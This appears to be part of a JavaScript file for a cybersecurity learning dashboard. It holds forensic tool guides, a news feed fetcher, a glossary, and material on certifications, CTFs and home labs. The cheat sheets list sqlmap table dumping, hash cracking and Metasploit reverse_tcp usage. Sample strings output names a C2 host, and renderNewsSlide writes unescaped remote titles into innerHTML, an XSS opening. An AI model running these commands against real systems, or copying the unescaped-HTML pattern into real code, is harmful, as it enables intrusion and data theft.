            'Disk analysis and forensic investigation',
            'File system analysis',
            'Deleted file recovery',
            'Timeline creation and analysis',
            'Incident response'
        ]
    },
    Autopsy: {
        title: 'AUTOSPY - Digital Forensics Platform',
        category: 'FORENSICS',
        description: 'Graphic interface to The Sleuth Kit and other digital forensics tools.',
        install: {
            linux: 'Download from https://www.autopsy.com/download\n./autopsy',
            windows: 'Download installer from https://www.autopsy.com/download',
            macos: 'Download DMG from https://www.autopsy.com/download'
        },
        protocol: [
            { step: 'Install Autopsy', detail: 'Download and install from official website.' },
            { step: 'Create Case', detail: 'Launch Autopsy and create a new investigation case.' },
            { step: 'Add Data Source', detail: 'Add disk image, directory, or physical drive to analyze.' },
            { step: 'Run Ingest Modules', detail: 'Select forensic modules to run against the data.' },
            { step: 'Review Results', detail: 'Examine extracted files, deleted files, and artifacts.' },
            { step: 'Generate Report', detail: 'Create a forensic report documenting all findings.' }
        ],
        commands: [
            { name: './autopsy', desc: 'Launch Autopsy GUI application' },
            { name: 'New Case', desc: 'Create a new forensic investigation case' },
            { name: 'Add Data Source', desc: 'Select disk image, drive, or files to analyze' },
            { name: 'Ingest Modules', desc: 'Choose modules: file type, keyword search, hash matching' },
            { name: 'Keyword Search', desc: 'Search all data for specific keywords' },
            { name: 'Report Generator', desc: 'Export findings as HTML or PDF report' }
        ],
        output: `Case: Corporate_Investigation_2024
Data Source: evidence_image.ewf
Size: 45.2 GB
Items: 1,234,567

Ingest Module Results:
- File Type Identification: 15,234 files identified
- Keyword Search: 42 matches found
- Hash Matching: 3 known bad files detected
- Web Artifacts: 156 browser history entries
- Timeline: 2,341 file system events

Suspicious Files:
- C:\\Users\\user\\Documents\\secrets.txt (4.2 KB)
- C:\\Users\\user\\Downloads\\malware.exe (1.8 MB)`,
        useCases: [
            'Digital forensics investigations',
            'Incident response and breach analysis',
            'Law enforcement evidence examination',
            'Corporate internal investigations',
            'Malware analysis and artifact recovery'
        ]
    },
    Volatility: {
        title: 'VOLATILITY - Memory Forensics Framework',
        category: 'FORENSICS',
        description: 'Advanced memory forensics framework for incident response and malware analysis.',
        install: {
            linux: 'pip3 install volatility3\n\n# Or from source:\ngit clone https://github.com/volatilityfoundation/volatility3.git\ncd volatility3\npython3 vol.py -h',
            windows: 'Download from https://github.com/volatilityfoundation/volatility3/releases\nRun with Python',
            macos: 'pip3 install volatility3'
        },
        protocol: [
            { step: 'Install Volatility', detail: 'Install via pip or clone from GitHub.' },
            { step: 'Obtain Memory Image', detail: 'Get a memory dump (.raw, .vmem, .dmp, etc.) from the target.' },
            { step: 'Identify Profile', detail: 'Use imageinfo to determine the correct profile.' },
            { step: 'Run Plugins', detail: 'Execute relevant plugins (pslist, netscan, malfind, etc.).' },
            { step: 'Analyze Output', detail: 'Review plugin output for malicious activity.' },
            { step: 'Document Findings', detail: 'Record all suspicious processes and artifacts.' }
        ],
        commands: [
            { name: 'python3 vol.py -f memdump.raw imageinfo', desc: 'Identify memory image profile' },
            { name: 'python3 vol.py -f memdump.raw windows.pslist.PsList', desc: 'List running processes' },
            { name: 'python3 vol.py -f memdump.raw windows.netscan.NetScan', desc: 'List network connections' },
            { name: 'python3 vol.py -f memdump.raw windows.malfind.Malfind', desc: 'Find injected code' },
            { name: 'python3 vol.py -f memdump.raw windows.cmdline.CmdLine', desc: 'Show process command lines' }
        ],
        output: `Volatility 3 Framework 2.4.1
Progress:  100.00%   PDB scanning finished

       Pid   Name         CreateTime            Offset
------- ------ ------------ ------------------------
   244  smss.exe 2024-01-15 10:00:00 0x00000000` + `3abc1000
   312  csrss.exe 2024-01-15 10:00:01 0x00000000` + `3abc2000
   340  wininit.exe 2024-01-15 10:00:02 0x00000000` + `3abc3000
   456  explorer.exe 2024-01-15 10:00:05 0x00000000` + `3abc4000
   1234  malicious.exe 2024-01-15 14:20:00 0x00000000` + `3abc5000`,
        useCases: [
            'Memory forensics and analysis',
            'Incident response and malware analysis',
            'Process and network connection analysis',
            'Code injection detection',
            'Live memory acquisition analysis'
        ]
    },
    Strings: {
        title: 'STRINGS - Extract Printable Strings',
        category: 'FORENSICS',
        description: 'Extract printable character sequences from binary files for analysis.',
        install: {
            linux: 'sudo apt install binutils\n# strings is included in binutils package',
            windows: 'Download from https://sourceware.org/binutils/\nOr use Sysinternals strings.exe',
            macos: 'brew install binutils'
        },
        protocol: [
            { step: 'Identify Target File', detail: 'Select the binary file you want to analyze.' },
            { step: 'Run Strings', detail: 'Execute strings command on the binary file.' },
            { step: 'Filter Output', detail: 'Use grep to filter interesting strings.' },
            { step: 'Analyze Results', detail: 'Look for URLs, IP addresses, filenames, and error messages.' },
            { step: 'Save Output', detail: 'Redirect output to a file for further analysis.' }
        ],
        commands: [
            { name: 'strings malware.exe', desc: 'Extract all printable strings' },
            { name: 'strings -n 8 malware.exe', desc: 'Show strings of 8+ characters' },
            { name: 'strings -e l malware.exe', desc: 'Show little-endian 16-bit strings' },
            { name: 'strings malware.exe | grep http', desc: 'Filter for URLs' },
            { name: 'strings -a malware.exe', desc: 'Scan entire file, not just data sections' }
        ],
        output: `!This program cannot be run in DOS mode
Rich
PE\0\0
.text
.data
.rsrc
kernel32.dll
user32.dll
ws2_32.dll
WinExec
CreateProcess
http://evil.com/c2
cmd.exe /c
C:\Windows\Temp\payload.exe
MZ
This program must be run under Win32`,
        useCases: [
            'Malware analysis',
            'Binary file examination',
            'Extracting embedded URLs and IPs',
            'Finding hidden data in files',
            'Reverse engineering'
        ]
    },
    Wireshark: {
        title: 'WIRESHARK - Network Protocol Analyzer',
        category: 'FORENSICS',
        description: 'World\'s foremost network protocol analyzer for deep packet inspection.',
        install: {
            linux: 'sudo apt update\nsudo apt install wireshark -y',
            windows: 'Download from https://www.wireshark.org/download.html',
            macos: 'brew install --cask wireshark'
        },
        protocol: [
            { step: 'Install Wireshark', detail: 'Install Wireshark with capture permissions.' },
            { step: 'Select Interface', detail: 'Choose the network interface to capture from.' },
            { step: 'Start Capture', detail: 'Click the start capture button to begin recording traffic.' },
{ step: 'Apply Filters', detail: 'Use display filters to narrow down traffic.' },
            { step: 'Export Results', detail: 'Save captures or export specific packets for analysis.' }
        ],
        commands: [
            { name: 'wireshark', desc: 'Launch Wireshark GUI application' },
            { name: 'tshark -i eth0', desc: 'CLI version: capture on interface eth0' },
            { name: 'tshark -r capture.pcap', desc: 'Read and analyze a saved capture file' },
            { name: 'tcp.port==80', desc: 'Display filter: show only HTTP traffic' },
            { name: 'http.request.method=="POST"', desc: 'Display filter: show only HTTP POST requests' },
            { name: 'ip.addr==192.168.1.10', desc: 'Display filter: traffic to/from specific IP' },
            { name: 'dns', desc: 'Display filter: show only DNS traffic' }
        ],
        output: `Frame 1: 78 bytes on wire (624 bits), 78 bytes captured (624 bits)
Ethernet II, Src: 00:0c:29:xx:xx:xx, Dst: 00:50:56:xx:xx:xx
Internet Protocol Version 4, Src: 192.168.1.10, Dst: 93.184.216.34
Transmission Control Protocol, Src Port: 54321, Dst Port: 80, Seq: 1, Len: 52
Hypertext Transfer Protocol
GET / HTTP/1.1\r\n
Host: example.com\r\n
User-Agent: curl/7.68.0\r\n
Accept: */*\r\n\r\n`,
        useCases: [
            'Network troubleshooting and connectivity issues',
            'Security analysis and intrusion detection',
            'Protocol development and debugging',
            'Network forensics and incident response',
            'Bandwidth and performance analysis'
        ]
    }
};

// ============================================
// LIVE NEWS FROM MULTIPLE SOURCES
// ============================================

const fallbackNews = [
    { title: 'New zero-day vulnerabilities discovered in widely-used software', source: 'Cyber News', ups: 1500, comments: 89, url: 'https://thehackernews.com/' },
    { title: 'Major data breach affects millions of user records globally', source: 'Security Alert', ups: 2300, comments: 156, url: 'https://www.bleepingcomputer.com/' },
    { title: 'Latest ransomware techniques targeting enterprise networks', source: 'Threat Intel', ups: 1800, comments: 203, url: 'https://krebsonsecurity.com/' },
    { title: 'Security researchers unveil new mitigation strategies', source: 'Research Lab', ups: 950, comments: 67, url: 'https://www.csoonline.com/' },
    { title: 'Government issues emergency security advisory', source: 'Gov Advisory', ups: 2100, comments: 144, url: 'https://www.cisa.gov/news-events/cybersecurity-advisories' },
    { title: 'Popular password manager confirms security incident', source: 'Vendor Notice', ups: 1650, comments: 112, url: 'https://arstechnica.com/security/' }
];

let newsPosts = [];
let newsIndex = 0;
let newsAutoRefresh = null;

async function fetchCyberNews() {
    try {
        const newsContainer = document.getElementById('cyberNews');
        const newsTime = document.getElementById('newsTime');
        const newsCounter = document.getElementById('newsCounter');
        if (!newsContainer) return;

        let allPosts = [];

        const subreddits = ['cybersecurity', 'netsec'];
        for (const sub of subreddits) {
            try {
                const response = await fetch('https://www.reddit.com/r/' + sub + '/hot.json?limit=5', {
                    headers: { 'User-Agent': 'CyberToolsDashboard/1.0' },
                    mode: 'cors'
                });
                if (response.ok) {
                    const data = await response.json();
                    const posts = data.data.children
                        .filter(function(child) { return !child.data.stickied && child.data.url; })
                        .map(function(child) {
                            return {
                                title: child.data.title,
                                ups: child.data.ups,
                                comments: child.data.num_comments,
                                subreddit: 'r/' + child.data.subreddit,
                                url: child.data.url
                            };
                        });
                    allPosts = allPosts.concat(posts);
                }
            } catch (err) {
                console.error('Reddit fetch error:', err);
            }
        }

        try {
            const hnResponse = await fetch('https://hacker-news.firebaseio.com/v0/newstories.json?print=pretty', {
                mode: 'cors'
            });
            if (hnResponse.ok) {
                const hnIds = await hnResponse.json();
                for (let i = 0; i < Math.min(5, hnIds.length); i++) {
                    try {
                        const itemResp = await fetch('https://hacker-news.firebaseio.com/v0/item/' + hnIds[i] + '.json?print=pretty', {
                            mode: 'cors'
                        });
                        if (itemResp.ok) {
                            const item = await itemResp.json();
                            if (item && item.title) {
                                allPosts.push({
                                    title: item.title,
                                    ups: item.score || 0,
                                    comments: item.descendants || 0,
                                    subreddit: 'Hacker News',
                                    url: item.url || ('https://news.ycombinator.com/item?id=' + item.id)
                                });
                            }
                        }
                    } catch (e) {}
                }
            }
        } catch (err) {
            console.error('HN fetch error:', err);
        }

        if (allPosts.length === 0) {
            allPosts = fallbackNews;
            newsContainer.style.borderLeft = '4px solid #ff5f5f';
        } else {
            newsContainer.style.borderLeft = '4px solid #00ff88';
        }

        allPosts.sort(function(a, b) { return b.ups - a.ups; });
        newsPosts = allPosts.slice(0, 5);
        newsIndex = 0;

        renderNewsSlide(newsContainer, newsPosts, 0, 'next');
        updateNewsTime(newsTime);
        updateNewsCounter(newsCounter, newsIndex, newsPosts.length);

        if (newsAutoRefresh) clearInterval(newsAutoRefresh);
        newsAutoRefresh = setInterval(function() {
            fetchCyberNews();
            addTerminalLine('News feed auto-refreshed (10 min interval)', 'output');
        }, 600000);
    } catch (err) {
        console.error('News fetch failed:', err);
        showFallbackNews();
    }
}

function showFallbackNews() {
    const newsContainer = document.getElementById('cyberNews');
    const newsTime = document.getElementById('newsTime');
    const newsCounter = document.getElementById('newsCounter');
    if (!newsContainer) return;

    newsContainer.style.borderLeft = '4px solid #ff5f5f';
    newsPosts = fallbackNews.slice(0, 5);
    newsIndex = 0;

    renderNewsSlide(newsContainer, newsPosts, 0, 'next');
    updateNewsTime(newsTime);
    updateNewsCounter(newsCounter, newsIndex, newsPosts.length);

    if (newsAutoRefresh) clearInterval(newsAutoRefresh);
    newsAutoRefresh = setInterval(function() {
        fetchCyberNews();
    }, 600000);
}

function renderNewsSlide(container, posts, index, direction) {
    if (!posts.length) {
        container.innerHTML = '<div class="news-item active"><div class="news-title">No news available</div></div>';
        return;
    }

    const post = posts[index];
    const slide = document.createElement('div');
    slide.className = 'news-item news-slide ' + (direction === 'next' ? 'slide-in-next' : 'slide-in-prev');
    slide.innerHTML = '<div class="news-meta"><span class="news-source">' + post.subreddit + '</span><span class="news-score">' + post.ups + ' ▲ ' + post.comments + '💬</span></div><div class="news-title">' + post.title + '</div><div class="news-click-hint">Click to read full article →</div>';

    slide.addEventListener('click', function() {
        if (post.url) {
            window.open(post.url, '_blank', 'noopener');
            addTerminalLine('Opened: ' + post.url, 'output');
        }
    });

    container.innerHTML = '';
    container.appendChild(slide);
}

function updateNewsCounter(element, current, total) {
    if (element) element.textContent = (current + 1) + ' / ' + total;
}

function navigateNews(direction) {
    if (!newsPosts.length) return;
    const container = document.getElementById('cyberNews');
    const newsTime = document.getElementById('newsTime');
    const newsCounter = document.getElementById('newsCounter');
    if (!container) return;

    if (direction === 'next') {
        newsIndex = (newsIndex + 1) % newsPosts.length;
    } else {
        newsIndex = (newsIndex - 1 + newsPosts.length) % newsPosts.length;
    }

    renderNewsSlide(container, newsPosts, newsIndex, direction);
    updateNewsTime(newsTime);
    updateNewsCounter(newsCounter, newsIndex, newsPosts.length);
}

function updateNewsTime(element) {
    if (!element) return;
    const now = new Date();
    element.textContent = 'Live: ' + now.toLocaleTimeString();
}

// ============================================
// LEARNING HUB - 12 EDUCATIONAL MODULES
// ============================================

const glossaryData = [
    { term: 'APT', def: 'Advanced Persistent Threat - A prolonged, targeted attack where an intruder gains access and remains undetected for an extended period.', category: 'Threats' },
    { term: 'Blue Team', def: 'Defenders who monitor, detect, and respond to security incidents within an organization.', category: 'Roles' },
    { term: 'Red Team', def: 'Offensive security professionals who simulate real-world attacks to test defenses.', category: 'Roles' },
    { term: 'Bug Bounty', def: 'A program where organizations reward researchers for finding and reporting vulnerabilities.', category: 'Career' },
    { term: 'Brute Force', def: 'An attack method that systematically tries all possible combinations until the correct one is found.', category: 'Attacks' },
    { term: 'C2 (Command & Control)', def: 'Infrastructure used by attackers to communicate with and control compromised systems.', category: 'Threats' },
    { term: 'CVE', def: 'Common Vulnerabilities and Exposures - A standardized identifier for publicly known security vulnerabilities.', category: 'Standards' },
    { term: 'CTF', def: 'Capture The Flag - A cybersecurity competition where participants solve security challenges.', category: 'Career' },
    { term: 'Cyber Kill Chain', def: 'A framework by Lockheed Martin describing the stages of a cyberattack from reconnaissance to actions on objectives.', category: 'Frameworks' },
    { term: 'DFIR', def: 'Digital Forensics and Incident Response - The practice of investigating and responding to security breaches.', category: 'Forensics' },
    { term: 'DNS Spoofing', def: 'An attack that corrupts DNS cache to redirect users to malicious websites.', category: 'Attacks' },
    { term: 'EDR', def: 'Endpoint Detection and Response - Security solutions that monitor endpoint activities for threats.', category: 'Defense' },
    { term: 'Exploit', def: 'Code or technique that takes advantage of a vulnerability to cause unintended behavior.', category: 'Attacks' },
    { term: 'Hashing', def: 'Converting data into a fixed-size string of characters, used for integrity verification and password storage.', category: 'Crypto' },
    { term: 'HoneyPot', def: 'A decoy system designed to attract and monitor attacker activity.', category: 'Defense' },
    { term: 'IDS/IPS', def: 'Intrusion Detection/Prevention System - Monitors network traffic for suspicious activity.', category: 'Defense' },
    { term: 'IOC', def: 'Indicator of Compromise - Evidence suggesting a system has been breached.', category: 'Forensics' },
    { term: 'Lateral Movement', def: 'Techniques attackers use to move through a network after initial compromise.', category: 'Attacks' },
    { term: 'Malware', def: 'Malicious software designed to damage, disrupt, or gain unauthorized access.', category: 'Threats' },
    { term: 'MITRE ATT&CK', def: 'A globally accessible knowledge base of adversary tactics and techniques.', category: 'Frameworks' },
    { term: 'OSINT', def: 'Open Source Intelligence - Gathering information from publicly available sources.', category: 'Recon' },
    { term: 'OWASP Top 10', def: 'A list of the most critical web application security risks.', category: 'Standards' },
    { term: 'Payload', def: 'The part of an exploit that performs the desired action on the target system.', category: 'Attacks' },
    { term: 'Pentest', def: 'Penetration Testing - An authorized simulated attack to evaluate security posture.', category: 'Career' },
    { term: 'Phishing', def: 'Social engineering attack that disguises as legitimate communication to steal credentials.', category: 'Attacks' },
    { term: 'Pivot', def: 'Using a compromised system to attack other systems in the network.', category: 'Attacks' },
    { term: 'Reconnaissance', def: 'The phase of gathering information about a target before an attack.', category: 'Recon' },
    { term: 'Reverse Shell', def: 'A shell that connects back to the attacker machine, giving them control.', category: 'Attacks' },
    { term: 'Risk Assessment', def: 'The process of identifying, evaluating, and prioritizing risks to an organization.', category: 'Defense' },
    { term: 'Rootkit', def: 'Malicious software that hides its presence and provides root-level access.', category: 'Threats' },
    { term: 'Social Engineering', def: 'Manipulating people into divulging confidential information or performing actions.', category: 'Attacks' },
    { term: 'SQL Injection', def: 'An attack that inserts malicious SQL code into application queries to manipulate databases.', category: 'Attacks' },
    { term: 'Steganography', def: 'The practice of hiding data within other non-suspicious files or media.', category: 'Forensics' },
    { term: 'Threat Hunting', def: 'Proactively searching for threats that have evaded detection systems.', category: 'Defense' },
    { term: 'Vulnerability', def: 'A weakness in a system that can be exploited by threats.', category: 'Standards' },
    { term: 'Watering Hole', def: 'An attack that compromises a website frequently visited by the target group.', category: 'Attacks' },
    { term: 'White Hat', def: 'An ethical hacker who uses skills legally to improve security.', category: 'Roles' },
    { term: 'XSS', def: 'Cross-Site Scripting - Injecting malicious scripts into web pages viewed by other users.', category: 'Attacks' },
    { term: 'Zero-Day', def: 'A vulnerability unknown to the vendor with no patch available.', category: 'Threats' },
    { term: 'Subnetting', def: 'Dividing a network into smaller logical segments for security and performance.', category: 'Networking' },
    { term: 'VPN', def: 'Virtual Private Network - Creates an encrypted tunnel for secure remote access.', category: 'Networking' },
    { term: 'Firewall', def: 'A network security device that monitors and filters traffic based on rules.', category: 'Defense' },
    { term: 'Privilege Escalation', def: 'Exploiting a flaw to gain higher access permissions than originally granted.', category: 'Attacks' },
    { term: 'Credential Harvesting', def: 'Collecting usernames and passwords through various attack techniques.', category: 'Attacks' },
    { term: 'Enumeration', def: 'Identifying and extracting information about systems, users, and services.', category: 'Recon' },
    { term: 'Fuzzing', def: 'Sending malformed or random data to a system to discover vulnerabilities.', category: 'Attacks' },
    { term: 'Sandboxing', def: 'Isolating code or processes to prevent them from affecting the rest of the system.', category: 'Defense' },
    { term: 'Supply Chain Attack', def: 'Compromising a trusted software or hardware supplier to reach downstream targets.', category: 'Threats' },
    { term: 'War Driving', def: 'Searching for wireless networks while moving around in a vehicle.', category: 'Recon' },
    { term: 'Whaling', def: 'A targeted phishing attack aimed at high-profile individuals like executives.', category: 'Attacks' }
];

const pathsData = [
    {
        level: 'beginner', title: 'Cybersecurity Foundations', duration: '0 - 6 Months',
        steps: [
            '<strong>Learn Networking Basics</strong> - Understand OSI model, TCP/IP, DNS, HTTP, ports, and protocols.',
            '<strong>Master Linux</strong> - Install Kali Linux, learn file system navigation, permissions, and command line.',
            '<strong>Learn Python Basics</strong> - Write scripts for automation, understand variables, loops, functions, and libraries.',
            '<strong>Study Security Fundamentals</strong> - CIA triad, common attack types, encryption basics, and authentication.',
            '<strong>Set Up Home Lab</strong> - Install VirtualBox, deploy Kali + Metasploitable + DVWA for safe practice.',
            '<strong>Practice on TryHackMe</strong> - Complete the Pre-Security and Beginner paths for guided learning.',
            '<strong>Take Security+</strong> - Study for and pass CompTIA Security+ to validate foundational knowledge.'
        ]
    },
    {
        level: 'intermediate', title: 'Offensive Security Skills', duration: '6 - 18 Months',
        steps: [
            '<strong>Web Application Security</strong> - Learn OWASP Top 10, SQLi, XSS, CSRF, SSRF through PortSwigger labs.',
            '<strong>Active Directory Attacks</strong> - Study Kerberoasting, Pass-the-Hash, DCSync, and lateral movement.',
            '<strong>Scripting & Automation</strong> - Build tools with Python, Bash, and PowerShell for penetration testing.',
            '<strong>Network Penetration</strong> - Master Nmap, Metasploit, proxy chains, and pivoting techniques.',
            '<strong>CTF Competitions</strong> - Participate in CTFtime events and solve challenges on HackTheBox.',
            '<strong>Bug Bounty Programs</strong> - Start hunting on HackerOne and Bugcrowd for real-world experience.',
            '<strong>Pursue CEH or GPEN</strong> - Obtain intermediate certifications to advance your career.'
        ]
    },
    {
        level: 'advanced', title: 'Expert & Specialization', duration: '18+ Months',
        steps: [
            '<strong>Red Team Operations</strong> - Learn advanced adversary emulation, C2 frameworks, and evasion techniques.',
            '<strong>Malware Analysis</strong> - Reverse engineer malware using IDA Pro, Ghidra, and debuggers.',
            '<strong>Cloud Security</strong> - Master AWS, Azure, and GCP security testing and configuration review.',
            '<strong>OSCP Certification</strong> - Prepare for the gold-standard hands-on penetration testing exam.',
            '<strong>Custom Exploit Development</strong> - Write buffer overflows, ROP chains, and kernel exploits.',
            '<strong>Security Research</strong> - Discover zero-days, contribute to CVE database, and publish findings.',
            '<strong>Lead & Mentor</strong> - Conduct red team engagements, write reports, and train junior analysts.'
        ]
    }
];

const cheatData = [
    { name: 'Nmap', cmds: [
        { cmd: 'nmap -sV target', desc: 'Service version detection' },
        { cmd: 'nmap -sC target', desc: 'Default scripts scan' },
        { cmd: 'nmap -A target', desc: 'Aggressive scan (OS, scripts, traceroute)' },
        { cmd: 'nmap -p- target', desc: 'Scan all 65535 ports' },
        { cmd: 'nmap -sn 192.168.1.0/24', desc: 'Ping sweep / host discovery' },
        { cmd: 'nmap --script vuln target', desc: 'Vulnerability detection scripts' },
        { cmd: 'nmap -oN scan.txt target', desc: 'Save output to file' }
    ]},
    { name: 'Metasploit', cmds: [
        { cmd: 'msfconsole', desc: 'Launch Metasploit console' },
        { cmd: 'search exploit_name', desc: 'Search for modules' },
        { cmd: 'use exploit/...', desc: 'Select an exploit module' },
        { cmd: 'set RHOSTS target', desc: 'Set target host' },
        { cmd: 'set PAYLOAD ...', desc: 'Select payload (e.g. reverse_tcp)' },
        { cmd: 'exploit', desc: 'Run the exploit' },
        { cmd: 'sessions -l', desc: 'List active sessions' }
    ]},
    { name: 'SQLmap', cmds: [
        { cmd: 'sqlmap -u "URL?id=1"', desc: 'Test URL parameter' },
        { cmd: 'sqlmap -u "URL" --dbs', desc: 'Enumerate databases' },
        { cmd: 'sqlmap -u "URL" -D db --tables', desc: 'List tables in database' },
        { cmd: 'sqlmap -u "URL" -D db -T users --dump', desc: 'Dump table contents' },
        { cmd: 'sqlmap -u "URL" --batch', desc: 'Automated (no prompts)' },
        { cmd: 'sqlmap -r request.txt', desc: 'Test from saved request file' }
    ]},
    { name: 'Wireshark/TShark', cmds: [
        { cmd: 'wireshark', desc: 'Launch GUI' },
        { cmd: 'tshark -i eth0', desc: 'Capture on interface (CLI)' },
        { cmd: 'filter: http', desc: 'Display HTTP traffic' },
        { cmd: 'filter: ip.addr==10.0.0.1', desc: 'Filter by IP' },
        { cmd: 'filter: tcp.port==443', desc: 'Filter by port' },
        { cmd: 'Ctrl+R', desc: 'Reload capture' }
    ]},
    { name: 'Linux Essentials', cmds: [
        { cmd: 'ls -la', desc: 'List files with details' },
        { cmd: 'find / -name "file"', desc: 'Find file by name' },
        { cmd: 'grep -r "pattern" .', desc: 'Recursive text search' },
        { cmd: 'chmod 755 file', desc: 'Set file permissions' },
        { cmd: 'ps aux', desc: 'List running processes' },
        { cmd: 'netstat -tuln', desc: 'List listening ports' },
        { cmd: 'cat file | grep x | sort', desc: 'Pipe commands together' }
    ]},
    { name: 'Hashing & Crypto', cmds: [
        { cmd: 'hash-identifier', desc: 'Identify hash type' },
        { cmd: 'john --wordlist=rockyou.txt hash.txt', desc: 'Crack with John' },
        { cmd: 'hashcat -m 0 hash.txt rockyou.txt', desc: 'Crack with Hashcat (MD5)' },
        { cmd: 'hashcat -m 1000 hash.txt rockyou.txt', desc: 'Crack NTLM hashes' },
        { cmd: 'sha256sum file', desc: 'Generate SHA-256 hash' },
        { cmd: 'openssl enc -d -aes-256-cbc', desc: 'Decrypt AES-256' }
    ]}
];

const certsData = [
    {
        name: 'CompTIA Security+', provider: 'CompTIA',
        desc: 'Industry-entry certification covering threats, attacks, cryptography, identity management, and risk management. Widely recognized as the starting point for cybersecurity careers.',
        duration: '3-6 months study', questions: '90 questions', price: '$392 USD', difficulty: 'easy'
    },
    {
        name: 'Certified Ethical Hacker (CEH)', provider: 'EC-Council',
        desc: 'Covers 20 modules including reconnaissance, scanning, enumeration, system hacking, web app hacking, and cloud security. Practical and theoretical knowledge of offensive tools.',
        duration: '3-6 months study', questions: '125 questions', price: '$1,199 USD', difficulty: 'medium'
    },
    {
        name: 'OSCP', provider: 'Offensive Security',
        desc: 'The gold-standard hands-on penetration testing certification. 24-hour practical exam where you must compromise multiple machines and write a professional report.',
        duration: '6-12 months preparation', questions: '24-hour practical lab', price: '$1,599+ USD', difficulty: 'hard'
    },
    {
        name: 'GPEN', provider: 'SANS / GIAC',
        desc: 'SANS Institute certification focusing on penetration testing methodologies, network exploitation, web app testing, and professional report writing.',
        duration: '4-6 months study', questions: '115 questions', price: '$9,495+ USD (course)', difficulty: 'hard'
    },
    {
        name: 'CRTP', provider: 'Altered Security',
        desc: 'Certified Red Team Professional - Focused entirely on Active Directory attacks in a hands-on lab environment. Highly respected in the red team community.',
        duration: '2-4 months preparation', questions: '48-hour practical exam', price: '$599+ USD', difficulty: 'hard'
    },
    {
        name: 'eJPT', provider: 'eLearnSecurity',
        desc: 'eLearnSecurity Junior Penetration Tester - An affordable, fully practical entry-level certification with a 48-hour hands-on exam.',
        duration: '2-3 months study', questions: '48-hour practical exam', price: '$249+ USD', difficulty: 'easy'
    }
];

const ctfData = [
    { icon: '🎯', name: 'TryHackMe', desc: 'Beginner-friendly guided rooms with hands-on labs. Perfect for learning cybersecurity from zero with structured paths.', tags: ['Beginner', 'Guided', 'Web', 'Networking'], url: 'https://tryhackme.com' },
    { icon: '🏴', name: 'HackTheBox', desc: 'Intermediate to advanced machines and challenges. Build your skills with realistic penetration testing scenarios.', tags: ['Intermediate', 'Machines', 'Challenges'], url: 'https://hackthebox.com' },
    { icon: '🏴‍☠️', name: 'OverTheWire', desc: 'Classic wargames starting with Bandit (Linux basics) and Natas (web security). Learn by doing in a fun format.', tags: ['Beginner', 'Wargames', 'Linux', 'Web'], url: 'https://overthewire.org' },
    { icon: '🚩', name: 'PicoCTF', desc: 'Free computer security competition designed for beginners. Great introduction to CTF-style challenges.', tags: ['Beginner', 'Students', 'Varied'], url: 'https://picoctf.org' },
    { icon: '📅', name: 'CTFtime', desc: 'Directory of CTF competitions worldwide. Find upcoming events, browse writeups, and track your team performance.', tags: ['Events', 'Community', 'Competitions'], url: 'https://ctftime.org' },
    { icon: '💿', name: 'VulnHub', desc: 'Downloadable vulnerable virtual machines for offline practice. Deploy and hack at your own pace.', tags: ['Offline', 'VMs', 'All Levels'], url: 'https://vulnhub.com' },
    { icon: '🔐', name: 'Root-Me', desc: 'Over 400 challenges across web, programming, crypto, forensics, and networking. Solve and learn progressively.', tags: ['All Levels', 'Varied', 'Crypto', 'Forensics'], url: 'https://root-me.org' },
    { icon: '🌐', name: 'PortSwigger Academy', desc: 'Free web security labs from the creators of Burp Suite. The best resource for learning web application security.', tags: ['Free', 'Web', 'Beginner-Advanced'], url: 'https://portswigger.net/web-security' },
    { icon: '🧪', name: 'PentesterLab', desc: 'Hands-on exercises teaching penetration testing techniques step by step. Great for systematic learning.', tags: ['Hands-on', 'Web', 'Systematic'], url: 'https://pentesterlab.com' },
    { icon: '🔑', name: 'CryptoHack', desc: 'Learn cryptography through interactive challenges. From basic ciphers to modern crypto attacks.', tags: ['Crypto', 'Interactive', 'All Levels'], url: 'https://cryptohack.org' }
];

const homelabData = [
    { title: 'Step 1: Install Virtualization Software', content: '<p>Download and install <strong>VirtualBox</strong> (free) or <strong>VMware Workstation Player</strong> from their official websites. Both allow you to run multiple virtual machines on your computer safely.</p><ol><li>Go to <code>virtualbox.org</code> and download the latest version</li><li>Run the installer with default settings</li><li>Restart your computer if prompted</li></ol>' },
    { title: 'Step 2: Install Kali Linux VM', content: '<p>Kali Linux is the primary penetration testing distribution with 600+ pre-installed security tools.</p><ol><li>Download the <strong>Kali Linux VirtualBox image</strong> from <code>offensive-security.com</code></li><li>In VirtualBox: <code>File > Import Appliance</code></li><li>Select the downloaded .ova file and click <code>Import</code></li><li>Start the VM and login (default: <code>root / toor</code>)</li></ol>' },
    { title: 'Step 3: Deploy Metasploitable 2', content: '<p>A deliberately vulnerable Linux VM for practicing exploits safely.</p><ol><li>Download from <code>sourceforge.net/projects/metasploitable</code></li><li>Import into VirtualBox (don\'t start it yet)</li><li>Change network adapter to <strong>Host-Only Adapter</strong></li><li>Start the VM - do NOT expose it to the internet</li></ol>' },
    { title: 'Step 4: Deploy DVWA', content: '<p>Damn Vulnerable Web Application - a PHP/MySQL web app for practicing web attacks.</p><ol><li>Download from <code>github.com/digininja/DVWA</code></li><li>Place in <code>/var/www/html/</code> on your Kali machine</li><li>Start Apache: <code>service apache2 start</code></li><li>Start MySQL: <code>service mysql start</code></li><li>Browse to <code>http://localhost/DVWA</code></li></ol>' },
    { title: 'Step 5: Network Configuration', content: '<p>Set up an isolated network so your lab cannot be reached from the outside.</p><ul><li>Use <strong>Host-Only Adapter</strong> for all lab VMs</li><li>Verify Kali cannot reach the internet while testing</li><li>Create snapshots before any exploit attempt</li><li>Never connect vulnerable VMs to your production network</li></ul>' },
    { title: 'Step 6: Take Snapshots', content: '<p>Snapshots let you instantly restore a VM to a clean state.</p><ol><li>Power off each VM after initial setup</li><li>Right-click VM > <code>Take Snapshot</code></li><li>Name it "Clean State"</li><li>Restore this snapshot before each practice session</li></ol><div class="info-box"><div class="info-title">Pro Tip</div><p>Always snapshot before running an exploit. If something breaks, one click restores everything.</p></div>' }
];

const vulnAppsData = [
    { icon: '🛡️', name: 'DVWA', desc: 'Damn Vulnerable Web Application - PHP/MySQL app with brute force, SQLi, XSS, CSRF, and file inclusion vulnerabilities at multiple difficulty levels.', tags: ['PHP', 'SQLi', 'XSS', 'CSRF'], url: 'https://github.com/digininja/DVWA' },
    { icon: '🐐', name: 'Juice Shop', desc: 'Modern OWASP-based vulnerable web app written in Node.js. 100+ challenges covering all OWASP Top 10 and beyond.', tags: ['Node.js', 'OWASP', '100+ Challenges'], url: 'https://github.com/juice-shop/juice-shop' },
